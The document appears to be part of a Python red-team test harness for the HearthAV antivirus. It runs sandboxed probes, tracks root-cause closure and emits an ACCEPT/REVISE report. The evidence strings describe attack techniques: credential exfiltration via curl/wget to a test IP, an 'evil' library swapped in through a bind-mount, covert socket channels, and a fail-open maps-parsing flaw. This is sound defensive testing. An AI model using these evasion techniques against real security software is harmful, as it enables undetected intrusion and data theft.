            "cargo test --offline --locked -p hearth-wall --lib behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups; "
            "cargo test --offline --locked -p hearth-wall --lib l5r6_ -- --nocapture; "
            "cargo test --offline --locked -p hearthd --features live --bin hearthd l5r6_ -- --nocapture"
        )
        cmd = [
            "docker", "run", "--rm", "--network", "none",
            "-u", f"{uid}:{gid}",
            "-v", f"{REPO_ROOT}:/repo:ro",
            "-v", f"{td_path}:/snippets:ro",
            "-v", f"{cargo_src}:/opt/cargo_ro:ro",
            "-e", "CARGO_HOME=/opt/cargo_ro",
            "-e", "CARGO_TARGET_DIR=/tmp/target",
            "hearthav-lab:phase3",
            "sh", "-c", script,
        ]
        proc = subprocess.run(cmd, capture_output=True, text=True, timeout=420)
        if proc.returncode != 0:
            raise RuntimeError(f"Docker Rust Law 5 R6 failed (rc={proc.returncode}):\n{proc.stdout[-2500:]}\n{proc.stderr[-2500:]}")

    parsed: dict[str, dict[str, Any]] = {}
    for line in proc.stdout.splitlines():
        if line.startswith("L5R6_RUST:"):
            _, pid, payload_json = line.split(":", 2)
            parsed[pid] = json.loads(payload_json)
    backup_test_ok = "behavior::tests::asymmetric_egress_requires_multiple_samples_and_excludes_backups ... ok" in proc.stdout
    return parsed, backup_test_ok


# ---------------------------------------------------------------------------
# New Root Cause Registry (Populated Exclusively from Empirically Broken Probes)
# ---------------------------------------------------------------------------
def build_new_root_causes(results: dict[str, dict[str, Any]]) -> list[dict[str, Any]]:
    broken_ids = {r["root_cause_id"] for r in results.values() if (not r["defended"]) and r.get("root_cause_id")}
    catalog = [
        {
            "id": "RC-27",
            "severity": "MEDIUM",
            "workstream": "1A",
            "keeps_open": None,
            "title": "maps_has_untrusted_exec_for() fails open (`else { continue; }`) whenever split_maps_fields() rejects malformed lines (e.g., malformed hex dev `zz:01` or `00`, non-decimal inode) or empty `/proc/<pid>/maps` (`b\"\"`)",
            "location": "HearthAV/core/bins/hearthd/src/defenses.rs:388-401",
            "exploit_poc": results.get("L5R6-1A-01", {}).get("evidence", ""),
            "fix_guidance": (
                "In `HearthAV/core/bins/hearthd/src/defenses.rs:388-401` (`maps_has_untrusted_exec_for`): "
                "(1) reject empty maps buffers (`if text.trim().is_empty() { return true; }`); "
                "(2) for each line, skip blank lines only (`if line.trim().is_empty() { continue; }`), "
                "and FAIL CLOSED (`return true;`) whenever `split_maps_fields(line)` returns `None` instead of `continue;`; "
                "(3) add Rust unit tests asserting `maps_has_untrusted_exec_for()` returns `true` (REJECTED) for malformed "
                "hex `dev` (`zz:01`, `00`), non-decimal `inode`, truncated lines, and empty `b\"\"`."
            ),
        },
    ]
    return [rc for rc in catalog if rc["id"] in broken_ids]


def main() -> int:
    ap = argparse.ArgumentParser(description="Quiet Shield v1 Independent Red-Team Suite — Law 5 Round 6 (Law5-R6)")
    ap.add_argument("--kvm-worker", action="store_true", help="Internal mode: execute KVM-side probes and emit JSON")
    ap.add_argument("--output", default=str(DEFAULT_REPORT_PATH), help="Output JSON report path")
    args = ap.parse_args()

    if args.kvm_worker:
        res = run_kvm_worker()
        print("L5R6_KVM_JSON:" + json.dumps(res, sort_keys=True))
        return 0

    probes = build_probe_catalog()
    overlap, prior_checked = verify_zero_sha256_overlap_352(probes)
    print(f"[Law5-R6] Catalog built: {len(probes)} probes | SHA-256 overlap with {prior_checked} prior items (240+32+26+20+18+16): {overlap}")

    print("[Law5-R6] Running Modalities 1 & 2: Host Python + Host Linux unprivileged userns + Live Compiled Host Rust defenses.rs...")
    py_shared = run_host_python_probes()
    host_userns = py_shared["host_userns"]

    print("[Law5-R6] Running Modality 3: Host C11 harnesses (real 3-arg sensor.bpf.c, self.bpf.c)...")
    c11_shared = run_host_c11_probes()

    print("[Law5-R6] Running Modality 4: Air-gapped Linux 6.8 KVM worker via vm_runner.py...")
    kvm_cmd = [
        sys.executable,
        str(HEARTH_ROOT / "tests/vm/hearthshell_vm_lab/vm_runner.py"),
        "exec",
        "--timeout", "120",
        "--cmd", "python3 -B /workspace/research/quiet_shield_v1/redteam/run_rt_law5_r6.py --kvm-worker",
    ]
    kvm_proc = subprocess.run(kvm_cmd, cwd=REPO_ROOT, capture_output=True, text=True, timeout=180)
    kvm_line = next((ln for ln in kvm_proc.stdout.splitlines() if ln.startswith("L5R6_KVM_JSON:")), None)
    if kvm_proc.returncode != 0 or kvm_line is None:
        raise RuntimeError(f"KVM Law5-R6 worker failed (rc={kvm_proc.returncode}):\n{kvm_proc.stdout[-2000:]}\n{kvm_proc.stderr[-2000:]}")
    kvm_res = json.loads(kvm_line.split("L5R6_KVM_JSON:", 1)[1])
    kvm_1a_maps = kvm_res.pop("_kvm_1a_maps")
    kvm_1c_wire = kvm_res.pop("_kvm_1c_wire")

    print("[Law5-R6] Running Modality 5: Offline Docker Rust probes (hearthav-lab:phase3, /repo:ro, --network none)...")
    rust_parsed, backup_test_ok = run_docker_rust_probes(kvm_1a_maps, kvm_1c_wire, host_userns)

    all_results: dict[str, dict[str, Any]] = {}
    all_results.update(kvm_res)

    # Combine Host Python 3-manifest parity into L5R6-1E-02
    e02 = all_results["L5R6-1E-02"]
    e02_ok = bool(e02["passed"]) and bool(py_shared["rc10_manifests_ok"])
    all_results["L5R6-1E-02"] = {
        "defended": e02_ok,
        "passed": e02_ok,
        "root_cause_id": None if e02_ok else "RC-10",
        "evidence": f"{e02['evidence']}, all_3_manifests_byte_match={py_shared['rc10_manifests_ok']}.",
    }

    # Assemble Workstream 1A
    r1a01 = rust_parsed["L5R6-1A-01"]
    h_atlas = host_userns["atlas_bind"]
    h_rust = host_userns["rc26_live"]["host_rust"]
    kvm_1a_rogues = bool(kvm_1a_maps["rogue_space_lines"]) and bool(kvm_1a_maps["rogue_cr_lines"])
    makedev_ok = (r1a01["makedev_matches"] == 8)
    rc25_core_ok = (
        makedev_ok
        and kvm_1a_rogues
        and bool(h_rust["desk_bind_rejected"])
        and bool(r1a01["rej_live_atlas_bind"])
        and bool(r1a01["rej_mismatch_ino"])
        and bool(r1a01["rej_mismatch_dev_maj"])
        and bool(r1a01["rej_mismatch_dev_min"])
        and bool(r1a01["rej_zero_ino"])
        and bool(r1a01["rej_hardlink"])
        and bool(r1a01["rej_space"])
        and bool(r1a01["rej_cr"])
    )
    malformed_fail_closed_ok = (
        bool(r1a01["split_none_zz"])
        and bool(r1a01["split_none_00"])
        and bool(r1a01["rej_maps_zz_atlas"])
        and bool(r1a01["rej_maps_00_atlas"])
        and bool(r1a01["rej_maps_zz_tmp"])
        and bool(r1a01["rej_maps_00_tmp"])
        and bool(r1a01["rej_maps_bad_ino"])
        and bool(r1a01["rej_maps_empty"])
    )
    def_1a01 = rc25_core_ok and malformed_fail_closed_ok
    all_results["L5R6-1A-01"] = {
        "defended": def_1a01,
        "passed": def_1a01,
        "rc25_core_ok": rc25_core_ok,
        "malformed_fail_closed_ok": malformed_fail_closed_ok,
        "root_cause_id": None if def_1a01 else ("RC-25" if not rc25_core_ok else "RC-27"),
        "evidence": (
            f"linux_makedev vs libc::makedev={r1a01['makedev_matches']}/8 exact; "
            f"live Host CLONE_NEWUSER|CLONE_NEWNS bind-mount over libhs_atlas.so "
            f"(good_ino={h_atlas['good_ino']} vs evil_ino={h_atlas['evil_ino']}, contains_deleted={h_atlas['contains_deleted']}) "
            f"rejected: HostRust={h_rust['desk_bind_rejected']}, DockerRust={r1a01['rej_live_atlas_bind']}; "
            f"Docker Rust libhs_atlas.so matrix: mismatch_ino={r1a01['rej_mismatch_ino']}, "
            f"mismatch_dev_maj={r1a01['rej_mismatch_dev_maj']}, mismatch_dev_min={r1a01['rej_mismatch_dev_min']}, "
            f"zero_ino={r1a01['rej_zero_ino']}, hardlink_nlink2={r1a01['rej_hardlink']}, "
            f"kvm_space_evil={r1a01['rej_space']}, kvm_cr_suffix={r1a01['rej_cr']}; "
            f"malformed hex dev / maps fail-closed check: split_maps_fields_none(zz:01={r1a01['split_none_zz']}, 00={r1a01['split_none_00']}), "
            f"maps_has_untrusted_exec_for_rejected(zz:01_atlas={r1a01['rej_maps_zz_atlas']}, 00_atlas={r1a01['rej_maps_00_atlas']}, "
            f"zz:01_tmp={r1a01['rej_maps_zz_tmp']}, 00_tmp={r1a01['rej_maps_00_tmp']}, bad_ino={r1a01['rej_maps_bad_ino']}, empty={r1a01['rej_maps_empty']})."
        ),
    }

    r26 = host_userns["rc26_live"]
    hr = r26["host_rust"]
    dc = r26["diff_causal"]
    sq = r26["seqpacket"]
    rust_rc26_ok = (
        bool(hr["self_same_ns"])
        and (not bool(hr["plain_same_ns"]))
        and (not bool(hr["plain_verified"]))
        and (not bool(hr["ctor_same_ns"]))
        and (not bool(hr["ctor_verified"]))
    )
    py_immune_rc26_ok = (
        (not bool(r26["py_immune_plain"]))
        and (not bool(r26["py_immune_ctor"]))
        and (not bool(sq.get("immune_conn_verified", True)))
        and bool(sq.get("uid_not_zero"))
        and bool(dc["immune_same_ns_true"])
        and bool(dc["immune_child_ns_false"])
    )
    py_selfid_rc26_ok = (
        (not bool(r26["py_selfid_plain"]))
        and (not bool(r26["py_selfid_ctor"]))
        and bool(dc["selfid_same_ns_true"])
        and bool(dc["selfid_child_ns_false"])
    )
    def_1a02 = (
        bool(r26["ctor_ran"])
        and bool(r26["exe_dev_ino_match"])
        and bool(r26["user_ns_differs"])
        and rust_rc26_ok
        and py_immune_rc26_ok
        and py_selfid_rc26_ok
    )
    all_results["L5R6-1A-02"] = {
        "defended": def_1a02,
        "passed": def_1a02,
        "root_cause_id": None if def_1a02 else "RC-26",
        "evidence": (
            f"Live Host CLONE_NEWUSER|CLONE_NEWNS bind-mount ctor over {r26['target_dso']} "
            f"({r26['ctor_line']}, exe_dev_ino_match={r26['exe_dev_ino_match']}, "
            f"parent_ns={r26['parent_user_ns']} != child_ns={r26['ctor_user_ns']}, "
            f"SO_PEERCRED uid_not_zero={sq.get('uid_not_zero')} peer_uid={sq.get('peer_uid')}): "
            f"Host Rust same_user_namespace(self={hr['self_same_ns']}, plain_child={hr['plain_same_ns']}, ctor_child={hr['ctor_same_ns']}), "
            f"is_verified_alerts_peer(plain={hr['plain_verified']}, ctor={hr['ctor_verified']}); "
            f"Python hearth_immune_ipc.is_verified_control_peer(plain={r26['py_immune_plain']}, ctor={r26['py_immune_ctor']}, "
            f"seqpacket={sq.get('immune_conn_verified')}, diff_same_ns={dc['immune_same_ns_true']}/child_ns_rej={dc['immune_child_ns_false']}); "
            f"Python self_identity.is_hearthav_process(plain={r26['py_selfid_plain']}, ctor={r26['py_selfid_ctor']}, "
            f"diff_same_ns={dc['selfid_same_ns_true']}/child_ns_rej={dc['selfid_child_ns_false']})."
        ),
    }

    r1a03 = rust_parsed["L5R6-1A-03"]
    r_mir = rust_parsed["L5R6-1A-03-MIRAGE"]
    rc12_ok = r1a03["env_over_none"] and r1a03["env_vars_rej"] and r1a03["tracer_rej"] and r1a03["sym_chain_ok"]
    def_1a03 = rc12_ok and r1a03["rc01_ok"] and r_mir["rc02_ok"] and py_shared["rc03_ok"] and py_shared["rc11_ok"]
    all_results["L5R6-1A-03"] = {
        "defended": def_1a03,
        "passed": def_1a03,
        "root_cause_id": None if def_1a03 else "RC-12",
        "evidence": (
            f"RC-12 regressions: >64KiB env(65600B) fail-closed={r1a03['env_over_none']}, 5 forbidden vars rej={r1a03['env_vars_rej']}, "
            f"TracerPid(4321) rej={r1a03['tracer_rej']}, 5-component symlink walk={r1a03['sym_chain_ok']}; "
            f"1A regressions: RC-01={r1a03['rc01_ok']}, RC-02={r_mir['rc02_ok']}, RC-03={py_shared['rc03_ok']}, RC-11={py_shared['rc11_ok']}."
        ),
    }

    r1a04 = rust_parsed["L5R6-1A-04"]
    same_ns_all_true = (
        bool(r1a04["docker_same_ns_self"])
        and bool(hr["self_same_ns"])
        and bool(r26["py_selfid_self"])
        and bool(r26["py_immune_self"])
    )
    pass_1a04 = (
        bool(kvm_1a_maps["loaded_all_4"])
        and bool(kvm_1a_maps["benign_inos_match"])
        and bool(r1a04["live_4_accepted"])
        and bool(r1a04["native_libffi_accepted"])
        and same_ns_all_true
    )
    all_results["L5R6-1A-04"] = {
        "defended": pass_1a04,
        "passed": pass_1a04,
        "root_cause_id": None if pass_1a04 else "RC-20",
        "evidence": (
            f"KVM loaded all 4 0o644 nlink=1 desktop libs={kvm_1a_maps['loaded_all_4']} (inos_match_lstat={kvm_1a_maps['benign_inos_match']}); "
            f"Docker Rust live libc::dlopen mapped {r1a04['matched_4']}/4 libs & accepted={r1a04['live_4_accepted']}; "
            f"native /usr/bin/hearth-ctl + libc.so.6 + [vdso] + anonymous r-xp libffi trampoline under None accepted={r1a04['native_libffi_accepted']}; "
            f"same_user_namespace(self): HostRust={hr['self_same_ns']}, DockerRust={r1a04['docker_same_ns_self']}, "
            f"PySelfID(self)={r26['py_selfid_self']}, PyImmune(self)={r26['py_immune_self']}."
        ),
    }

    # Assemble Workstream 1C
    r1c_ipc = rust_parsed["L5R6-1C-01-IPC"]
    r1c_wall = rust_parsed["L5R6-1C-01-WALL"]
    ipc_econn_ok = bool(r1c_ipc["rejected_by_rust"]) and bool(r1c_ipc["py_returned_false"]) and (not bool(r1c_ipc["py_returned_true"]))
    all_4_ok = all(kvm_1c_wire["ok_results"].values()) and len(kvm_1c_wire["frames"]) == 4
    neg_map = kvm_1c_wire["neg_results"]
    all_5_neg_false = all(v is False for v in neg_map.values()) and len(neg_map) == 5
    rust_4_acc = r1c_wall["acc_scr"] and r1c_wall["acc_hold"] and r1c_wall["acc_num"] and r1c_wall["acc_str"]
    rust_4_trig = (
        r1c_wall["trig_scr"] and r1c_wall["trig_hold"] and r1c_wall["trig_num"]
        and r1c_wall["trig_str"] and r1c_wall["num_key_match"] and r1c_wall["str_ep_match"]
    )
    def_1c01 = ipc_econn_ok and all_4_ok and all_5_neg_false and rust_4_acc and rust_4_trig
    all_results["L5R6-1C-01"] = {
        "defended": def_1c01,
        "passed": def_1c01,
        "root_cause_id": None if def_1c01 else "RC-23",
        "evidence": (
            f"Live Rust Listener::request_verified ECONNRESET -> Python send_wall_cue_ipc() False={ipc_econn_ok}; "
            f"KVM 6-case SEQPACKET matrix: 5 neg False={all_5_neg_false} ({neg_map}), 4 b'ok' True={all_4_ok}; "
            f"compiled Rust Wall::apply_mesh_cue(): 4/4 accepted={rust_4_acc}, "
            f"live triggers(scr={r1c_wall['trig_scr']}, hold={r1c_wall['trig_hold']}, "
            f"num={r1c_wall['trig_num']}, str_203.0.113.91:443={r1c_wall['trig_str']})."
        ),
    }

    r1c02 = rust_parsed["L5R6-1C-02"]
    def_1c02 = all("Sever" in r1c02[k] for k in ("curl_3m", "curl_10m", "wget_3m", "wget_10m")) and backup_test_ok
    all_results["L5R6-1C-02"] = {
        "defended": def_1c02,
        "passed": def_1c02,
        "root_cause_id": None if def_1c02 else "RC-15",
        "evidence": (
            f"Compiled hearth-wall Autonomous cred exfil to 198.51.100.77:443: curl(3MiB)={r1c02['curl_3m']}, "
            f"curl(10MiB)={r1c02['curl_10m']}, wget(3MiB)={r1c02['wget_3m']}, wget(10MiB)={r1c02['wget_10m']}; "
            f"upstream backup test={backup_test_ok}."
        ),
    }

    r1c03 = rust_parsed["L5R6-1C-03"]
    pass_1c03 = all(v == "None" for v in r1c03.values()) and len(r1c03) == 8
    all_results["L5R6-1C-03"] = {
        "defended": pass_1c03,
        "passed": pass_1c03,
        "root_cause_id": None if pass_1c03 else "RC-15",
        "evidence": f"Compiled hearth-wall 8 benign twins (5 MiB curl/wget non-cred + rsync/firefox/ssh/openvpn/cargo/git): {r1c03} ({sum(1 for v in r1c03.values() if v != 'None')}/8 FP).",
    }

    # Assemble Workstream 1D
    r1d01 = rust_parsed["L5R6-1D-01"]
    rc16 = py_shared["rc16"]
    def_1d01 = (
        all(rc16["inst_acc"]) and all(rc16["inst_rej"])
        and all(rc16["guard_acc"]) and all(rc16["guard_rej"])
        and r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4
        and rc16["shell_496_ok"] and len(rc16["residual_hits"]) == 0
    )
    all_results["L5R6-1D-01"] = {
        "defended": def_1d01,
        "passed": def_1d01,
        "root_cause_id": None if def_1d01 else "RC-16",
        "evidence": (
            f"Boundary UIDs [60000..65533] vs [0,999,65534,65535]: installer.account()={sum(rc16['inst_acc'])}/6 & {sum(rc16['inst_rej'])}/4; "
            f"guard.CORE_UID={sum(rc16['guard_acc'])}/6 & {sum(rc16['guard_rej'])}/4; Rust ABI->Wall->Responses={r1d01['rust_acc']}/6 & {r1d01['rust_rej']}/4; "
            f"shell_496_ok={rc16['shell_496_ok']}; residual <60000 refs={len(rc16['residual_hits'])}."
        ),
    }

    r1d02 = rust_parsed["L5R6-1D-02"]
    sc11 = c11_shared["sensor_c11"]
    sf11 = c11_shared["self_c11"]
    storm_ok = (
        (not r1d02["loss_12"]) and (not r1d02["loss_90"])
        and all("Sever" in r1d02[k] for k in ("unver_12", "py_12", "curl_12", "unver_90", "py_90", "curl_90"))
    )
    bpf_ok = bool(sc11["ok"]) and (sf11["blocked"] == 7) and bool(sf11["pid1_ok"]) and bool(sf11["daemon_ok"]) and (r1d02["covert_hits"] == 3)
    def_1d02 = storm_ok and bpf_ok
    all_results["L5R6-1D-02"] = {
        "defended": def_1d02,
        "passed": def_1d02,
        "root_cause_id": None if def_1d02 else "RC-17",
        "evidence": (
            f"UidStorm(1000) attackers: loss_12={r1d02['loss_12']}, loss_90={r1d02['loss_90']}, "
            f"12-eq=({r1d02['unver_12']},{r1d02['py_12']},{r1d02['curl_12']}), 90-rot=({r1d02['unver_90']},{r1d02['py_90']},{r1d02['curl_90']}); "
            f"C11 sensor ok={bool(sc11['ok'])} (sat1_ino={sc11['sat1_ino']}, sens={sc11['sens']}/1024); "
            f"C11 self blocked={sf11['blocked']}/7 (pid1={bool(sf11['pid1_ok'])}, daemon={bool(sf11['daemon_ok'])}); "
            f"Rust covert AF_PACKET/AF_VSOCK/AF_XDP={r1d02['covert_hits']}/3."
        ),
    }

    r1d03 = rust_parsed["L5R6-1D-03"]
    all_12 = list(r1d03["b12"]) + list(r1d03["b90"])
    pass_1d03 = all(v == "None" for v in all_12)
    all_results["L5R6-1D-03"] = {
        "defended": pass_1d03,
        "passed": pass_1d03,
        "root_cause_id": None if pass_1d03 else "RC-17",
        "evidence": f"UidStorm(1000) 6 benign twins (rsync/borg/thunderbird/git/firefox/ssh): 12-eq={r1d03['b12']}, 90-rot={r1d03['b90']} ({sum(1 for v in all_12 if v != 'None')}/12 collateral alerts).",
    }

    # Authoritative status of ALL 26 prior root causes (RC-01..RC-26)
    prior_rc_status = {
        "RC-01": "CLOSED" if r1a03["rc01_ok"] else "OPEN",
        "RC-02": "CLOSED" if r_mir["rc02_ok"] else "OPEN",
        "RC-03": "CLOSED" if py_shared["rc03_ok"] else "OPEN",
        "RC-04": "CLOSED" if all_results["L5R6-1B-01"].get("rc04_ok") else "OPEN",
        "RC-05": "CLOSED" if (all_results["L5R6-1B-01"].get("rc05_ok") and all_results["L5R6-1B-02"]["passed"]) else "OPEN",
        "RC-06": "CLOSED" if (all_results["L5R6-1C-01"]["defended"] and all_results["L5R6-1C-02"]["defended"]) else "OPEN",
        "RC-07": "CLOSED" if (r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4) else "OPEN",
        "RC-08": "CLOSED" if (storm_ok and bool(sc11["ok"])) else "OPEN",
        "RC-09": "CLOSED" if bpf_ok else "OPEN",
        "RC-10": "CLOSED" if all_results["L5R6-1E-02"]["passed"] else "OPEN",
        "RC-11": "CLOSED" if py_shared["rc11_ok"] else "OPEN",
        "RC-12": "CLOSED" if rc12_ok else "OPEN",
        "RC-13": "CLOSED" if all_results["L5R6-1B-01"].get("cross_proc_ok") else "OPEN",
        "RC-14": "CLOSED" if all_results["L5R6-1C-01"]["defended"] else "OPEN",
        "RC-15": "CLOSED" if (all_results["L5R6-1C-02"]["defended"] and all_results["L5R6-1C-03"]["passed"]) else "OPEN",
        "RC-16": "CLOSED" if all_results["L5R6-1D-01"]["defended"] else "OPEN",
        "RC-17": "CLOSED" if (storm_ok and all_results["L5R6-1D-03"]["passed"]) else "OPEN",
        "RC-18": "CLOSED" if all_results["L5R6-1E-01"].get("rc18_ok") else "OPEN",
        "RC-19": "CLOSED" if (all_results["L5R6-1B-01"].get("cross_proc_ok") and all_results["L5R6-1B-01"].get("restart_dup_ok") and all_results["L5R6-1B-02"]["passed"]) else "OPEN",
        "RC-20": "CLOSED" if (rc25_core_ok and all_results["L5R6-1A-04"]["passed"]) else "OPEN",
        "RC-21": "CLOSED" if all_results["L5R6-1E-01"].get("rc21_ok") else "OPEN",
        "RC-22": "CLOSED" if all_results["L5R6-1C-01"]["defended"] else "OPEN",
        "RC-23": "CLOSED" if all_results["L5R6-1C-01"]["defended"] else "OPEN",
        "RC-24": "CLOSED" if rc25_core_ok else "OPEN",
        "RC-25": "CLOSED" if rc25_core_ok else "OPEN",
        "RC-26": "CLOSED" if all_results["L5R6-1A-02"]["defended"] else "OPEN",
    }

    probe_records: list[dict[str, Any]] = []
    probes_defended = 0
    probes_broken = 0
    bt_passed = 0
    bt_total = 0
    for p in probes:
        r = all_results[p["id"]]
        rec = {
            **p,
            "defended": bool(r["defended"]),
            "passed": bool(r["passed"]),
            "root_cause_id": r.get("root_cause_id"),
            "evidence": r["evidence"],
        }
        probe_records.append(rec)
        if p["probe_type"] == "benign_twin":
            bt_total += 1
            if rec["passed"]:
                bt_passed += 1
        if rec["defended"]:
            probes_defended += 1
        else:
            probes_broken += 1

    new_rcs = build_new_root_causes(all_results)
    all_26_closed = all(v == "CLOSED" for v in prior_rc_status.values())
    verdict = (
        "ACCEPT"
        if (all_26_closed and probes_broken == 0 and bt_passed == bt_total and overlap == 0 and len(new_rcs) == 0)
        else "REVISE"
    )

    report = {
        "round": "Law5-R6",
        "commit": AUDITED_COMMIT,
        "verdict": verdict,
        "prior_rc_status": prior_rc_status,
        "total_probes": len(probe_records),
        "probes_defended": probes_defended,
        "probes_broken": probes_broken,
        "benign_twins_passed": bt_passed,
        "benign_twins_total": bt_total,
        "sha256_overlap_with_prior_352": overlap,
        "probes": probe_records,
        "new_root_causes": new_rcs,
    }
    out_path = Path(args.output)
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print(f"\n[Law5-R6] Verdict: {verdict}")
    print(f"[Law5-R6] Prior RCs CLOSED: {sum(1 for v in prior_rc_status.values() if v == 'CLOSED')}/26 (OPEN: {[k for k, v in prior_rc_status.items() if v != 'CLOSED']})")
    print(f"[Law5-R6] Probes: {probes_defended}/{len(probe_records)} defended, {probes_broken} broken | Benign Twins: {bt_passed}/{bt_total}")
    print(f"[Law5-R6] SHA-256 overlap vs prior 352: {overlap}")
    print(f"[Law5-R6] New Root Causes: {[rc['id'] for rc in new_rcs]}")
    for rec in probe_records:
        mark = "PASS" if rec["defended"] else "BROKEN"
        print(f"  [{mark}] {rec['id']} ({rec['workstream']}, {rec['probe_type']}): {rec['evidence']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
